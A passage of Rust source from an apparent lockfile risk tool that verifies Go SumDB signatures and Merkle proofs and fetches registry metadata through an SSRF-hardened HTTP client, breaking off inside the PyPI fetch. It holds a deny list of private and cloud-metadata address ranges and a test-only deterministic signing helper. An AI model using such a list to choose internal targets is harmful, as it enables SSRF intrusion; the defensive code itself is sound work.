        let (name, sig_b64) = rest.split_once(' ').ok_or_else(|| {
            LrdError::Transparency("malformed signed note: invalid signature line".to_string())
        })?;
        if name.is_empty() || sig_b64.is_empty() || sig_b64.contains(' ') {
            return Err(LrdError::Transparency(
                "malformed signed note: invalid signature line".to_string(),
            ));
        }
        sigs.push((name, sig_b64));
    }
    if sigs.is_empty() {
        return Err(LrdError::Transparency(
            "malformed signed note: no signature lines".to_string(),
        ));
    }
    Ok((body, sigs))
}

fn same_verifier_key(a: &C2spVerifierKey, b: &C2spVerifierKey) -> bool {
    a.name == b.name && a.key_hash == b.key_hash && a.public_key == b.public_key
}

/// Verify a Go SumDB C2SP Ed25519 signed note against the pinned official verifier key plus any
/// explicitly configured `extra_trusted_keys`, confirm the signed lookup record matches the locked
/// `go:zip` and/or `go:mod` hashes, and verify the RFC 6962 Merkle inclusion proof when sibling
/// hashes are provided.
///
/// A verifier key embedded in the proof is never trusted on its own: if present it must match a
/// trusted key, otherwise verification fails.
pub fn verify_go_sumdb_proof(
    proof: &GoSumdbProof,
    expected_module: &str,
    expected_version: &str,
    expected_zip_h1: Option<&str>,
    expected_mod_h1: Option<&str>,
    extra_trusted_keys: &[String],
) -> Result<GoSumdbVerification, LrdError> {
    if expected_zip_h1.is_none() && expected_mod_h1.is_none() {
        return Err(LrdError::Transparency(
            "no locked go.sum hash available to check against Go SumDB record".to_string(),
        ));
    }

    let mut trusted = vec![parse_c2sp_verifier_key(OFFICIAL_GO_SUMDB_KEY)?];
    for k in extra_trusted_keys {
        trusted.push(parse_c2sp_verifier_key(k)?);
    }
    let candidates: Vec<C2spVerifierKey> = match proof.verifier_key.as_deref() {
        Some(advertised) => {
            let adv = parse_c2sp_verifier_key(advertised)?;
            if !trusted.iter().any(|t| same_verifier_key(t, &adv)) {
                return Err(LrdError::Transparency(format!(
                    "Go SumDB verifier key '{}' is not trusted (configure it with --sumdb-key or policy sumdb_keys)",
                    adv.name
                )));
            }
            vec![adv]
        }
        None => trusted,
    };

    let (body, sig_lines) = split_signed_note(&proof.signed_note)?;

    let mut verified_by: Option<String> = None;
    'outer: for vkey in &candidates {
        for &(signer_name, sig_b64) in &sig_lines {
            if signer_name != vkey.name {
                continue;
            }
            let raw_sig = base64::engine::general_purpose::STANDARD
                .decode(sig_b64)
                .map_err(|_| {
                    LrdError::Transparency("invalid base64 in C2SP signature line".to_string())
                })?;
            if raw_sig.len() != 68 {
                return Err(LrdError::Transparency(
                    "C2SP Ed25519 signature payload must be 4-byte hash + 64-byte signature"
                        .to_string(),
                ));
            }
            if raw_sig[..4] != vkey.key_hash {
                continue;
            }
            let pk = PublicKey::from_slice(&vkey.public_key).map_err(|_| {
                LrdError::Transparency("invalid Ed25519 public key bytes".to_string())
            })?;
            let sig = Signature::from_slice(&raw_sig[4..68]).map_err(|_| {
                LrdError::Transparency("invalid Ed25519 signature bytes".to_string())
            })?;
            pk.verify(body.as_bytes(), &sig).map_err(|_| {
                LrdError::Transparency("Go SumDB Ed25519 signature verification failed".to_string())
            })?;
            verified_by = Some(vkey.name.clone());
            break 'outer;
        }
    }

    if verified_by.is_none() {
        let names: Vec<&str> = candidates.iter().map(|k| k.name.as_str()).collect();
        return Err(LrdError::Transparency(format!(
            "no valid C2SP signature found for trusted verifier(s) {names:?}"
        )));
    }

    // Parse checkpoint body lines:
    //   go.sum database tree
    //   <tree_size>
    //   <base64(32-byte root hash)>
    let body_lines: Vec<&str> = body.lines().collect();
    if body_lines.len() < 3 || body_lines[0] != "go.sum database tree" {
        return Err(LrdError::Transparency(
            "unexpected Go SumDB checkpoint origin header".to_string(),
        ));
    }
    let tree_size: u64 = body_lines[1]
        .parse()
        .map_err(|_| LrdError::Transparency("invalid Go SumDB tree size".to_string()))?;
    let root_bytes = base64::engine::general_purpose::STANDARD
        .decode(body_lines[2].trim())
        .map_err(|_| LrdError::Transparency("invalid base64 Go SumDB root hash".to_string()))?;
    if root_bytes.len() != 32 {
        return Err(LrdError::Transparency(
            "Go SumDB root hash must be 32 bytes".to_string(),
        ));
    }

    // Verify the signed lookup record carries exactly the locked go:zip / go:mod hashes.
    let record_hash = |suffix: &str| -> Option<&str> {
        let want_ver = format!("{expected_version}{suffix}");
        proof.record_text.lines().find_map(|l| {
            let mut parts = l.split(' ');
            match (parts.next(), parts.next(), parts.next(), parts.next()) {
                (Some(m), Some(v), Some(h), None) if m == expected_module && v == want_ver => {
                    Some(h)
                }
                _ => None,
            }
        })
    };
    for (suffix, label, expected) in [
        ("", "zip", expected_zip_h1),
        ("/go.mod", "go.mod", expected_mod_h1),
    ] {
        let Some(expected) = expected else {
            continue;
        };
        match record_hash(suffix) {
            Some(h) if h == expected => {}
            Some(h) => {
                return Err(LrdError::Transparency(format!(
                    "Go SumDB record {label} hash for {expected_module} {expected_version}{suffix} is {h}, lockfile has {expected}"
                )));
            }
            None => {
                return Err(LrdError::Transparency(format!(
                    "Go SumDB record has no {label} line for {expected_module} {expected_version}{suffix}"
                )));
            }
        }
    }

    // Verify RFC 6962 Merkle inclusion proof when provided (or for a 1-leaf tree).
    let inclusion_verified =
        if !proof.inclusion_hashes.is_empty() || (tree_size == 1 && proof.record_id == 0) {
            let mut siblings = Vec::with_capacity(proof.inclusion_hashes.len());
            for b64 in &proof.inclusion_hashes {
                let b = base64::engine::general_purpose::STANDARD
                    .decode(b64.trim())
                    .map_err(|_| {
                        LrdError::Transparency("invalid base64 Merkle sibling hash".to_string())
                    })?;
                if b.len() != 32 {
                    return Err(LrdError::Transparency(
                        "Merkle sibling hash must be 32 bytes".to_string(),
                    ));
                }
                let mut arr = [0u8; 32];
                arr.copy_from_slice(&b);
                siblings.push(arr);
            }
            let computed = compute_rfc6962_inclusion_root(
                proof.record_id,
                tree_size,
                proof.record_text.as_bytes(),
                &siblings,
            )?;
            if computed.as_slice() != root_bytes.as_slice() {
                return Err(LrdError::Transparency(
                    "Go SumDB RFC 6962 Merkle inclusion proof root mismatch".to_string(),
                ));
            }
            true
        } else {
            false
        };

    Ok(GoSumdbVerification {
        verifier_name: verified_by.unwrap_or_default(),
        tree_size,
        note_signature_verified: true,
        inclusion_verified,
    })
}

/// RFC 6962 Merkle tree inclusion root computation (`leaf = SHA256(0x00 || data)`,
/// `node = SHA256(0x01 || left || right)`).
pub fn compute_rfc6962_inclusion_root(
    leaf_index: u64,
    tree_size: u64,
    leaf_data: &[u8],
    proof: &[[u8; 32]],
) -> Result<[u8; 32], LrdError> {
    if tree_size == 0 || leaf_index >= tree_size {
        return Err(LrdError::Transparency(format!(
            "invalid Merkle inclusion index {leaf_index} for tree_size {tree_size}"
        )));
    }
    let mut hash = rfc6962_leaf_hash(leaf_data);
    let mut idx = leaf_index;
    let mut last = tree_size - 1;
    let mut proof_iter = proof.iter();

    while last > 0 {
        if idx & 1 == 1 {
            let sibling = proof_iter.next().ok_or_else(|| {
                LrdError::Transparency("RFC 6962 inclusion proof too short".to_string())
            })?;
            hash = rfc6962_node_hash(sibling, &hash);
        } else if idx < last {
            let sibling = proof_iter.next().ok_or_else(|| {
                LrdError::Transparency("RFC 6962 inclusion proof too short".to_string())
            })?;
            hash = rfc6962_node_hash(&hash, sibling);
        }
        idx >>= 1;
        last >>= 1;
    }

    if proof_iter.next().is_some() {
        return Err(LrdError::Transparency(
            "RFC 6962 inclusion proof has trailing unused hashes".to_string(),
        ));
    }
    Ok(hash)
}

fn rfc6962_leaf_hash(data: &[u8]) -> [u8; 32] {
    let mut h = Sha256::new();
    h.update([0x00]);
    h.update(data);
    h.finalize().into()
}

fn rfc6962_node_hash(left: &[u8; 32], right: &[u8; 32]) -> [u8; 32] {
    let mut h = Sha256::new();
    h.update([0x01]);
    h.update(left);
    h.update(right);
    h.finalize().into()
}

/// Sign a Go SumDB checkpoint (`go.sum database tree\n<size>\n<root>\n`) with a deterministic
/// Ed25519 key derived from `seed_bytes`, returning `(signed_note, verifier_key)`.
/// Intended for tests and replay fixtures.
pub fn sign_go_sumdb_checkpoint(
    seed_bytes: [u8; 32],
    signer_name: &str,
    tree_size: u64,
    root: &[u8; 32],
) -> (String, String) {
    let kp = KeyPair::from_seed(Seed::new(seed_bytes));
    let pub_bytes = *kp.pk;

    let mut key_blob = Vec::with_capacity(33);
    key_blob.push(0x01);
    key_blob.extend_from_slice(&pub_bytes);

    let mut kh = Sha256::new();
    kh.update(signer_name.as_bytes());
    kh.update(b"\n");
    kh.update(&key_blob);
    let key_hash_digest = kh.finalize();
    let key_hash = &key_hash_digest[..4];

    let verifier_key = format!(
        "{signer_name}+{}+{}",
        hex::encode(key_hash),
        base64::engine::general_purpose::STANDARD.encode(&key_blob)
    );

    let body = format!(
        "go.sum database tree\n{tree_size}\n{}\n",
        base64::engine::general_purpose::STANDARD.encode(root)
    );
    let sig = kp.sk.sign(body.as_bytes(), None);

    let mut sig_blob = Vec::with_capacity(68);
    sig_blob.extend_from_slice(key_hash);
    sig_blob.extend_from_slice(sig.as_ref());

    let signed_note = format!(
        "{body}\n\u{2014} {signer_name} {}\n",
        base64::engine::general_purpose::STANDARD.encode(&sig_blob)
    );
    (signed_note, verifier_key)
}

/// Deterministic Ed25519 signed Go SumDB proof builder (using a raw 32-byte seed, no PEM headers)
/// for unit tests and the replay suite. The returned proof advertises its own verifier key, which
/// is only honoured when that key is explicitly configured as trusted.
pub fn build_signed_go_sumdb_proof(
    seed_bytes: [u8; 32],
    signer_name: &str,
    record_text: &str,
    sibling_record_text: Option<&str>,
) -> GoSumdbProof {
    let leaf0 = rfc6962_leaf_hash(record_text.as_bytes());
    let (tree_size, root, inclusion_hashes) = if let Some(sib_txt) = sibling_record_text {
        let leaf1 = rfc6962_leaf_hash(sib_txt.as_bytes());
        let r = rfc6962_node_hash(&leaf0, &leaf1);
        (
            2u64,
            r,
            vec![base64::engine::general_purpose::STANDARD.encode(leaf1)],
        )
    } else {
        (1u64, leaf0, Vec::new())
    };
    let (signed_note, verifier_key) =
        sign_go_sumdb_checkpoint(seed_bytes, signer_name, tree_size, &root);

    GoSumdbProof {
        record_id: 0,
        record_text: record_text.to_string(),
        signed_note,
        verifier_key: Some(verifier_key),
        inclusion_hashes,
    }
}

/// Escape Go module paths and versions for proxy/sumdb URLs (`A` -> `!a`).
pub fn escape_go_path(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    for ch in input.chars() {
        if ch.is_ascii_uppercase() {
            out.push('!');
            out.push(ch.to_ascii_lowercase());
        } else {
            out.push(ch);
        }
    }
    out
}

/// Compute the crates.io sparse index relative path for a crate name.
///
/// crates.io names are ASCII-only; a non-ASCII name cannot exist in the index, so an empty
/// path is returned instead of slicing through a multi-byte character.
pub fn crates_io_sparse_path(name: &str) -> String {
    if !name.is_ascii() {
        return String::new();
    }
    let lower = name.to_ascii_lowercase();
    match lower.len() {
        0 => String::new(),
        1 => format!("1/{lower}"),
        2 => format!("2/{lower}"),
        3 => format!("3/{}/{lower}", &lower[..1]),
        _ => format!("{}/{}/{lower}", &lower[..2], &lower[2..4]),
    }
}

// ---------------------------------------------------------------------------
// SSRF-Hardened Live Registry Provider (custom Resolver inside ureq::Agent)
// ---------------------------------------------------------------------------

/// Check whether an IP address is blocked under SSRF protections.
/// All IPv4 ranges are constructed via `Ipv4Addr::new(...)` (no private IPv4 literals).
pub fn is_ssrf_blocked_ip(ip: IpAddr, allow_loopback: bool) -> bool {
    match ip {
        IpAddr::V4(v4) => is_blocked_ipv4(v4, allow_loopback),
        IpAddr::V6(v6) => is_blocked_ipv6(v6, allow_loopback),
    }
}

/// IPv4 special-purpose blocks that are not globally reachable (IANA IPv4 special-purpose
/// address registry), as `(network, prefix_len)`. Built with `Ipv4Addr::new` so no address
/// literals appear in the source.
fn blocked_ipv4_ranges() -> [(Ipv4Addr, u8); 16] {
    [
        (Ipv4Addr::new(0, 0, 0, 0), 8),          // "this network"
        (Ipv4Addr::new(10, 0, 0, 0), 8),         // private-use
        (Ipv4Addr::new(100, 64, 0, 0), 10),      // shared address space
        (Ipv4Addr::new(127, 0, 0, 0), 8),        // loopback (handled separately as well)
        (Ipv4Addr::new(169, 254, 0, 0), 16),     // link-local (cloud metadata)
        (Ipv4Addr::new(172, 16, 0, 0), 12),      // private-use
        (Ipv4Addr::new(192, 0, 0, 0), 24),       // IETF protocol assignments
        (Ipv4Addr::new(192, 0, 2, 0), 24),       // documentation (TEST-NET-1)
        (Ipv4Addr::new(192, 88, 99, 0), 24),     // deprecated 6to4 relay anycast
        (Ipv4Addr::new(192, 168, 0, 0), 16),     // private-use
        (Ipv4Addr::new(198, 18, 0, 0), 15),      // benchmarking
        (Ipv4Addr::new(198, 51, 100, 0), 24),    // documentation (TEST-NET-2)
        (Ipv4Addr::new(203, 0, 113, 0), 24),     // documentation (TEST-NET-3)
        (Ipv4Addr::new(224, 0, 0, 0), 4),        // multicast
        (Ipv4Addr::new(240, 0, 0, 0), 4),        // reserved for future use
        (Ipv4Addr::new(255, 255, 255, 255), 32), // limited broadcast
    ]
}

fn ipv4_in(addr: Ipv4Addr, net: Ipv4Addr, prefix: u8) -> bool {
    let mask = if prefix == 0 {
        0
    } else {
        u32::MAX << (32 - u32::from(prefix))
    };
    (u32::from(addr) & mask) == (u32::from(net) & mask)
}

fn is_blocked_ipv4(v4: Ipv4Addr, allow_loopback: bool) -> bool {
    if v4.is_loopback() {
        return !allow_loopback;
    }
    blocked_ipv4_ranges()
        .iter()
        .any(|&(net, prefix)| ipv4_in(v4, net, prefix))
}

fn is_blocked_ipv6(v6: Ipv6Addr, allow_loopback: bool) -> bool {
    if v6.is_loopback() {
        return !allow_loopback;
    }
    if v6.is_unspecified() || v6.is_multicast() {
        return true;
    }
    // Unwrap IPv4-mapped IPv6 addresses (`::ffff:0:0/96`) and apply full IPv4 SSRF rules!
    if let Some(mapped_v4) = v6.to_ipv4_mapped() {
        return is_blocked_ipv4(mapped_v4, allow_loopback);
    }
    let seg = v6.segments();
    let embedded_v4 = |hi: u16, lo: u16| {
        let [a, b] = hi.to_be_bytes();
        let [c, d] = lo.to_be_bytes();
        Ipv4Addr::new(a, b, c, d)
    };
    // NAT64 well-known prefix `64:ff9b::/96`: the target is the embedded IPv4 address.
    // Loopback is never allowed through a translator, even with `--allow-local-registry`.
    if seg[..6] == [0x64, 0xff9b, 0, 0, 0, 0] {
        return is_blocked_ipv4(embedded_v4(seg[6], seg[7]), false);
    }
    // NAT64 local-use prefix `64:ff9b:1::/48` (RFC 8215) maps to arbitrary internal networks.
    if seg[0] == 0x64 && seg[1] == 0xff9b && seg[2] == 1 {
        return true;
    }
    // 6to4 `2002::/16`: the relay target is the IPv4 address embedded in bits 16..48.
    if seg[0] == 0x2002 {
        return is_blocked_ipv4(embedded_v4(seg[1], seg[2]), false);
    }
    // Deprecated IPv4-compatible addresses `::/96` (loopback/unspecified handled above).
    if seg[..6] == [0, 0, 0, 0, 0, 0] {
        return true;
    }
    let seg0 = seg[0];
    let is_ula = (seg0 & 0xfe00) == 0xfc00; // unique local, fc00::/7
    let is_link_local = (seg0 & 0xffc0) == 0xfe80; // fe80::/10
    let is_site_local = (seg0 & 0xffc0) == 0xfec0; // fec0::/10 (deprecated site-local)
    let is_documentation = (seg0 == 0x2001 && seg[1] == 0x0db8) // 2001:db8::/32
        || (seg0 == 0x3fff && seg[1] < 0x1000); // 3fff::/20 (RFC 9637)
                                                // IETF protocol assignments `2001::/23`: Teredo (obfuscated embedded IPv4), benchmarking,
                                                // ORCHID and other non-global blocks. No registry is served from here.
    let is_ietf_protocol = seg0 == 0x2001 && seg[1] < 0x0200;
    let is_discard_only = seg[..4] == [0x0100, 0, 0, 0]; // 100::/64
    let is_srv6_sid = seg0 == 0x5f00; // 5f00::/16 segment-routing SIDs
    is_ula
        || is_link_local
        || is_site_local
        || is_documentation
        || is_ietf_protocol
        || is_discard_only
        || is_srv6_sid
}

/// Custom `ureq` Resolver that validates every resolved `SocketAddr` right before TCP connect,
/// eliminating DNS-rebinding TOCTOU windows.
#[derive(Debug, Clone)]
struct SsrfGuardedResolver {
    allow_loopback: bool,
}

impl Resolver for SsrfGuardedResolver {
    fn resolve(
        &self,
        uri: &Uri,
        config: &Config,
        timeout: NextTimeout,
    ) -> Result<ResolvedSocketAddrs, ureq::Error> {
        // Loopback is only reachable when explicitly enabled AND the URL names a literal loopback
        // address; a hostname that merely resolves to loopback is treated like any other private
        // destination and blocked.
        let host = uri
            .host()
            .unwrap_or("")
            .trim_start_matches('[')
            .trim_end_matches(']');
        let literal_loopback = host.parse::<IpAddr>().is_ok_and(|ip| ip.is_loopback());
        let allow_loopback = self.allow_loopback && literal_loopback;
        let resolved = DefaultResolver::default().resolve(uri, config, timeout)?;
        let mut allowed = self.empty();
        for &addr in &resolved {
            if !is_ssrf_blocked_ip(addr.ip(), allow_loopback) && allowed.len() < 16 {
                allowed.push(addr);
            }
        }
        if allowed.is_empty() {
            return Err(ureq::Error::Io(std::io::Error::new(
                std::io::ErrorKind::PermissionDenied,
                "SSRF guard blocked connection to private, link-local, or loopback IP address",
            )));
        }
        Ok(allowed)
    }
}

/// Public registry hosts that metadata, redirects and archive downloads may target in live mode
/// (in addition to the hosts of the configured `LiveRegistryEndpoints`).
pub const DEFAULT_REGISTRY_HOSTS: &[&str] = &[
    "index.crates.io",
    "crates.io",
    "static.crates.io",
    "pypi.org",
    "files.pythonhosted.org",
    "registry.npmjs.org",
    "sum.golang.org",
    "proxy.golang.org",
];

/// Strictly parsed absolute `http(s)` URL.
#[derive(Debug, Clone, PartialEq, Eq)]
struct HttpUrl {
    https: bool,
    /// Lowercase host without IPv6 brackets.
    host: String,
    port: Option<u16>,
    /// Path plus optional query (always starts with `/`).
    path: String,
}

impl HttpUrl {
    fn origin(&self) -> String {
        let scheme = if self.https { "https" } else { "http" };
        let host = if self.host.contains(':') {
            format!("[{}]", self.host)
        } else {
            self.host.clone()
        };
        match self.port {
            Some(p) => format!("{scheme}://{host}:{p}"),
            None => format!("{scheme}://{host}"),
        }
    }
}

/// Parse an absolute `http://` / `https://` URL, rejecting anything with ambiguous authority
/// syntax (userinfo, backslashes, percent-encoding in the host, whitespace or control chars).
fn parse_http_url(url: &str) -> Option<HttpUrl> {
    if url
        .chars()
        .any(|c| c.is_whitespace() || c.is_control() || c == '\\')
    {
        return None;
    }
    let (https, rest) = match url.strip_prefix("https://") {
        Some(r) => (true, r),
        None => (false, url.strip_prefix("http://")?),
    };
    let auth_end = rest.find(['/', '?', '#']).unwrap_or(rest.len());
    let authority = &rest[..auth_end];
    let tail = rest[auth_end..].split('#').next().unwrap_or("");
    if authority.is_empty() || authority.contains('@') || authority.contains('%') {
        return None;
    }
    let (host, port_str) = if let Some(after) = authority.strip_prefix('[') {
        let end = after.find(']')?;
        let host = &after[..end];
        host.parse::<Ipv6Addr>().ok()?;
        let after_br = &after[end + 1..];
        let port = match after_br.strip_prefix(':') {
            Some(p) => Some(p),
            None if after_br.is_empty() => None,
            None => return None,
        };
        (host, port)
    } else {
        match authority.split_once(':') {
            Some((h, p)) => (h, Some(p)),
            None => (authority, None),
        }
    };
    if host.is_empty() {
        return None;
    }
    let port = match port_str {
        Some(p) => Some(p.parse::<u16>().ok()?),
        None => None,
    };
    let path = if tail.is_empty() {
        "/".to_string()
    } else if tail.starts_with('?') {
        format!("/{tail}")
    } else {
        tail.to_string()
    };
    Some(HttpUrl {
        https,
        host: host.to_ascii_lowercase(),
        port,
        path,
    })
}

/// Resolve a redirect `Location` (absolute, scheme-relative, absolute-path or relative-path)
/// against the URL that produced it.
fn resolve_location(current: &HttpUrl, location: &str) -> String {
    let loc = location.trim();
    if loc.contains("://") {
        return loc.to_string();
    }
    if let Some(rest) = loc.strip_prefix("//") {
        let scheme = if current.https { "https" } else { "http" };
        return format!("{scheme}://{rest}");
    }
    if loc.starts_with('/') {
        return format!("{}{loc}", current.origin());
    }
    let base_path = current.path.split('?').next().unwrap_or("/");
    if loc.starts_with('?') {
        return format!("{}{base_path}{loc}", current.origin());
    }
    let dir = match base_path.rfind('/') {
        Some(i) => &base_path[..=i],
        None => "/",
    };
    format!("{}{dir}{loc}", current.origin())
}

/// Make a registry-provided download path absolute against `base` (only same-origin paths or
/// absolute URLs are accepted; allowlisting happens at fetch time).
fn absolutize_registry_url(base: &str, candidate: &str) -> Option<String> {
    if candidate.starts_with("https://") || candidate.starts_with("http://") {
        return Some(candidate.to_string());
    }
    if candidate.starts_with('/') && !candidate.starts_with("//") {
        let b = parse_http_url(base)?;
        return Some(format!("{}{candidate}", b.origin()));
    }
    None
}

/// Configurable registry base URLs (defaults to official public HTTPS endpoints).
#[derive(Debug, Clone)]
pub struct LiveRegistryEndpoints {
    pub crates_sparse_base: String,
    pub crates_api_base: String,
    pub pypi_base: String,
    pub npm_base: String,
    pub go_sumdb_base: String,
    pub go_sumdb_verifier_key: String,
    pub go_proxy_base: String,
}

impl Default for LiveRegistryEndpoints {
    fn default() -> Self {
        Self {
            crates_sparse_base: "https://index.crates.io".to_string(),
            crates_api_base: "https://crates.io/api/v1/crates".to_string(),
            pypi_base: "https://pypi.org/pypi".to_string(),
            npm_base: "https://registry.npmjs.org".to_string(),
            go_sumdb_base: "https://sum.golang.org".to_string(),
            go_sumdb_verifier_key: OFFICIAL_GO_SUMDB_KEY.to_string(),
            go_proxy_base: "https://proxy.golang.org".to_string(),
        }
    }
}

/// Opt-in live HTTPS registry provider with resolver-level SSRF blocking, disabled ambient proxies,
/// manual HTTPS-only redirects, strict timeouts, and bounded response reads.
pub struct LiveRegistryProvider {
    agent: ureq::Agent,
    endpoints: LiveRegistryEndpoints,
    allowed_hosts: Vec<String>,
    allow_local_registry: bool,
    fetch_archives: bool,
    max_archive_bytes: usize,
}

impl LiveRegistryProvider {
    pub fn new(
        endpoints: LiveRegistryEndpoints,
        allow_local_registry: bool,
        fetch_archives: bool,
    ) -> Self {
        let config = Config::builder()
            .proxy(None)
            .max_redirects(0)
            .http_status_as_error(false)
            .timeout_global(Some(Duration::from_secs(12)))
            .build();
        let agent = ureq::Agent::with_parts(
            config,
            DefaultConnector::default(),
            SsrfGuardedResolver {
                allow_loopback: allow_local_registry,
            },
        );
        let mut allowed_hosts: Vec<String> = DEFAULT_REGISTRY_HOSTS
            .iter()
            .map(|h| h.to_string())
            .collect();
        for base in [
            &endpoints.crates_sparse_base,
            &endpoints.crates_api_base,
            &endpoints.pypi_base,
            &endpoints.npm_base,
            &endpoints.go_sumdb_base,
            &endpoints.go_proxy_base,
        ] {
            if let Some(u) = parse_http_url(base) {
                if !allowed_hosts.contains(&u.host) {
                    allowed_hosts.push(u.host);
                }
            }
        }
        Self {
            agent,
            endpoints,
            allowed_hosts,
            allow_local_registry,
            fetch_archives,
            max_archive_bytes: MAX_COMPRESSED_BYTES,
        }
    }

    /// Lower the archive download limit (defaults to the inspector's compressed-size limit).
    pub fn with_max_archive_bytes(mut self, max: usize) -> Self {
        self.max_archive_bytes = max.min(MAX_COMPRESSED_BYTES);
        self
    }

    /// Validate a request URL: HTTPS to an allowlisted registry host, or (only with
    /// `--allow-local-registry`) a URL whose host is a literal loopback address.
    fn validate_url(&self, url: &str) -> Result<HttpUrl, String> {
        let parsed = parse_http_url(url)
            .ok_or_else(|| format!("refused malformed or non-HTTP(S) URL '{url}'"))?;
        let literal_loopback = parsed
            .host
            .parse::<IpAddr>()
            .is_ok_and(|ip| ip.is_loopback());
        if literal_loopback {
            if self.allow_local_registry {
                return Ok(parsed);
            }
            return Err(format!(
                "refused loopback URL '{url}' (requires --allow-local-registry)"
            ));
        }
        if !parsed.https {
            return Err(format!(
                "refused non-HTTPS URL '{url}' (HTTPS required; http allowed only on literal loopback addresses with --allow-local-registry)"
            ));
        }
        if !self.allowed_hosts.contains(&parsed.host) {
            return Err(format!(
                "refused URL '{url}': host '{}' is not on the registry host allowlist",
                parsed.host
            ));
        }
        Ok(parsed)
    }

    fn get_bytes_bounded(
        &self,
        start_url: &str,
        max_bytes: usize,
    ) -> Result<Option<Vec<u8>>, EvidenceError> {
        let unavailable = EvidenceError::Unavailable;
        let mut current = start_url.to_string();
        for _hop in 0..=MAX_REDIRECT_HOPS {
            let parsed = self.validate_url(&current).map_err(unavailable)?;
            let resp = self
                .agent
                .get(&current)
                .header(
                    "User-Agent",
                    concat!("lockfile-risk-diff/", env!("CARGO_PKG_VERSION")),
                )
                .call()
                .map_err(|e| unavailable(format!("HTTP request failed for '{current}': {e}")))?;

            let status = resp.status().as_u16();
            if status == 404 {
                return Ok(None);
            }
            if matches!(status, 301 | 302 | 303 | 307 | 308) {
                let loc = resp
                    .headers()
                    .get("location")
                    .and_then(|v| v.to_str().ok())
                    .ok_or_else(|| {
                        unavailable(format!("redirect without Location header from '{current}'"))
                    })?;
                current = resolve_location(&parsed, loc);
                continue;
            }
            if !(200..300).contains(&status) {
                return Err(unavailable(format!(
                    "unexpected HTTP {status} from '{current}'"
                )));
            }
            // A declared length over the limit is refused before reading any of the body.
            let declared = resp
                .headers()
                .get("content-length")
                .and_then(|v| v.to_str().ok())
                .and_then(|v| v.trim().parse::<u64>().ok());
            if let Some(len) = declared {
                if len > max_bytes as u64 {
                    return Err(EvidenceError::LimitExceeded(format!(
                        "response from '{current}' declares {len} bytes, over the {max_bytes} byte limit"
                    )));
                }
            }

            let mut reader = resp.into_body().into_reader().take((max_bytes as u64) + 1);
            let mut buf = Vec::new();
            reader.read_to_end(&mut buf).map_err(|e| {
                unavailable(format!(
                    "failed reading response body from '{current}': {e}"
                ))
            })?;
            if buf.len() > max_bytes {
                return Err(EvidenceError::LimitExceeded(format!(
                    "response from '{current}' exceeded {max_bytes} byte limit"
                )));
            }
            return Ok(Some(buf));
        }
        Err(unavailable(format!(
            "exceeded {MAX_REDIRECT_HOPS} redirects fetching '{start_url}'"
        )))
    }

    fn fetch_cargo_meta(
        &self,
        name: &str,
        version: &str,
    ) -> Result<Option<RegistryPackageMeta>, String> {
        let mut meta = RegistryPackageMeta::default();
        let mut found = false;

        // 1. Crates.io sparse index (authoritative cksum + yanked)
        let sparse_url = format!(
            "{}/{}",
            self.endpoints.crates_sparse_base.trim_end_matches('/'),
            crates_io_sparse_path(name)
        );
        if let Some(bytes) = self.get_bytes_bounded(&sparse_url, MAX_METADATA_BODY_BYTES)? {
            let text = String::from_utf8_lossy(&bytes);
            for line in text.lines() {
                if let Ok(v) = serde_json::from_str::<serde_json::Value>(line) {
                    if v.get("vers").and_then(|x| x.as_str()) == Some(version) {
                        found = true;
                        if let Some(ck) = v.get("cksum").and_then(|x| x.as_str()) {
                            meta.checksums
                                .insert("crate".to_string(), ck.to_ascii_lowercase());
                        }
                        meta.yanked = v.get("yanked").and_then(|x| x.as_bool()).unwrap_or(false);
                        break;
                    }
                }
            }
        }

        // 2. Crates.io API (publish freshness + published_by + repo URL)
        let api_url = format!(
            "{}/{name}/{version}",
            self.endpoints.crates_api_base.trim_end_matches('/')
        );
        if let Ok(Some(bytes)) = self.get_bytes_bounded(&api_url, MAX_METADATA_BODY_BYTES) {
            if let Ok(v) = serde_json::from_slice::<serde_json::Value>(&bytes) {
                if let Some(ver_obj) = v.get("version") {
                    found = true;
                    if let Some(ca) = ver_obj.get("created_at").and_then(|x| x.as_str()) {
                        meta.published_at = Some(ca.to_string());
                    }
                    if let Some(pub_by) = ver_obj
                        .get("published_by")
                        .and_then(|x| x.get("login"))
                        .and_then(|x| x.as_str())
                    {
                        // `published_by` is only the uploading account, not the owner set, so it
                        // is reported as the publisher and never as maintainer data.
                        meta.publisher = Some(pub_by.to_string());
                    }
                    if let Some(ck) = ver_obj.get("checksum").and_then(|x| x.as_str()) {
                        meta.checksums
                            .entry("crate".to_string())
                            .or_insert_with(|| ck.to_ascii_lowercase());
                    }
                    if ver_obj
                        .get("yanked")
                        .and_then(|x| x.as_bool())
                        .unwrap_or(false)
                    {
                        meta.yanked = true;
                    }
                    if let Some(dl) = ver_obj.get("dl_path").and_then(|x| x.as_str()) {
                        meta.archive_url =
                            absolutize_registry_url(&self.endpoints.crates_api_base, dl);
                    }
                }
            }
        }

        Ok(if found { Some(meta) } else { None })
    }

    fn fetch_pypi_meta(
        &self,
        name: &str,
        version: &str,
    ) -> Result<Option<RegistryPackageMeta>, String> {
        let url = format!(
            "{}/{name}/{version}/json",
            self.endpoints.pypi_base.trim_end_matches('/')
        );
        let Some(bytes) = self.get_bytes_bounded(&url, MAX_METADATA_BODY_BYTES)? else {
            return Ok(None);
        };
        let v: serde_json::Value = serde_json::from_slice(&bytes)
            .map_err(|e| format!("invalid PyPI JSON for {name}@{version}: {e}"))?;

        let mut meta = RegistryPackageMeta::default();
        if let Some(info) = v.get("info") {
            // `author`, `maintainer` and their e-mail fields are free-form, upload-supplied
            // credits, not registry accounts: they say nothing about who can publish. The JSON
            // API exposes no account/role data, so publisher and maintainers stay unknown and
            // LRD-006 cannot fire on ordinary credit changes.
            meta.yanked = info
                .get("yanked")
                .and_then(|x| x.as_bool())
                .unwrap_or(false);
            if let Some(urls) = info.get("project_urls").and_then(|x| x.as_object()) {
                for key in ["Source", "Repository", "Homepage", "GitHub"] {
                    if let Some(u) = urls.get(key).and_then(|x| x.as_str()) {
                        meta.repository_url = Some(u.to_string());
                        break;
                    }
                }
            }
        }

        if let Some(files) = v.get("urls").and_then(|x| x.as_array()) {
            let mut earliest_upload: Option<String> = None;
            for f in files {
                let packagetype = f.get("packagetype").and_then(|x| x.as_str()).unwrap_or("");
                let filename = f
                    .get("filename")
                    .and_then(|x| x.as_str())
                    .unwrap_or("artifact");
                let prefix = if packagetype == "sdist" {
                    "sdist"
                } else {
                    "wheel"
                };
                if let Some(sha) = f
                    .get("digests")
                    .and_then(|d| d.get("sha256"))
                    .and_then(|x| x.as_str())
                {
                    meta.checksums
